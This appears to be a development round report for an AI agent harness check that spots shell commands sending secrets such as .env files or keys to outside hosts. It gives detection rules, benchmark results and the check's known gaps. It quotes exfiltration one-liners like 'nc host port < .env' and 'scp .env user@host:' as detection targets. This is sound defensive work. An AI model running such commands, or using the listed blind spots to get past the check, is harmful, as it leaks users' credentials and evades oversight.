# Tools round 127: secret_destination_check reads destinations that are not URLs

**Gap from round 126.** The check saw only scheme://host and git@host:, so three held-out leaks went through:
`nc host port < .env`, `scp .env user@host:` and a DNS lookup carrying the key.

**Change** (`harness/tools/redact.py`, `command_hosts`, same flag). Per command segment (shlex; `$(...)` and backticks
kept as one word; leading VAR=..., sudo, env, exec, timeout, nohup skipped), the destination of network programs:
nc/ncat/netcat/telnet/ftp/sftp/ssh/mosh/socat (first non-option argument, ssh value options skipped, user@ and :port
stripped), scp/rsync (host: arguments), dig/nslookup/host/ping/drill/traceroute/whois (the queried domain after any
substituted part, and @server), curl/wget/httpie arguments without a scheme that look like hosts (not file names), mail
recipients' domains, and /dev/tcp|udp/host/ anywhere. Local hosts stay allowed.

**Bench** (`python3 -m harness.tools.bench.secret_destination`, redaction + check):

| set | legit uses that work | leaks |
|---|---|---|
| dev, 4 + 5 | 4 | 0 |
| held-out 1, 5 + 4 | 5 | 0 |
| held-out 2, 3 + 4 | 2 (gh CLI with no host still blocked) | 0 |
| held-out 3, 3 + 5 (round 126: 3 leaks) | 3 | 0 (first run of this round 1, a pipe inside $(...) split the dig command; fixed) |
| held-out 4, 3 + 7 (ncat, ssh, rsync, nslookup, /dev/tcp, mail, curl without scheme; private ssh/scp and own-service curl as legit), written before this round's code ran, run once | 3 | 0 |

Redaction alone leaks 7 of 7 on held-out 4 (the file and shell variables go out untouched).

**Checks.** Suite 1,144 OK; efficiency clean; 18-family ablation full vs -secret_destination_check identical (138/162,
cost 25.273, 3,613 steps, 0 refusals); tools_catalog identical.

**Limits.** Programs not on the lists (a custom client, a script file that reads the env) and hosts built at run time
are not seen; that is what the egress allowlist is for. MCP tool arguments are still not checked.
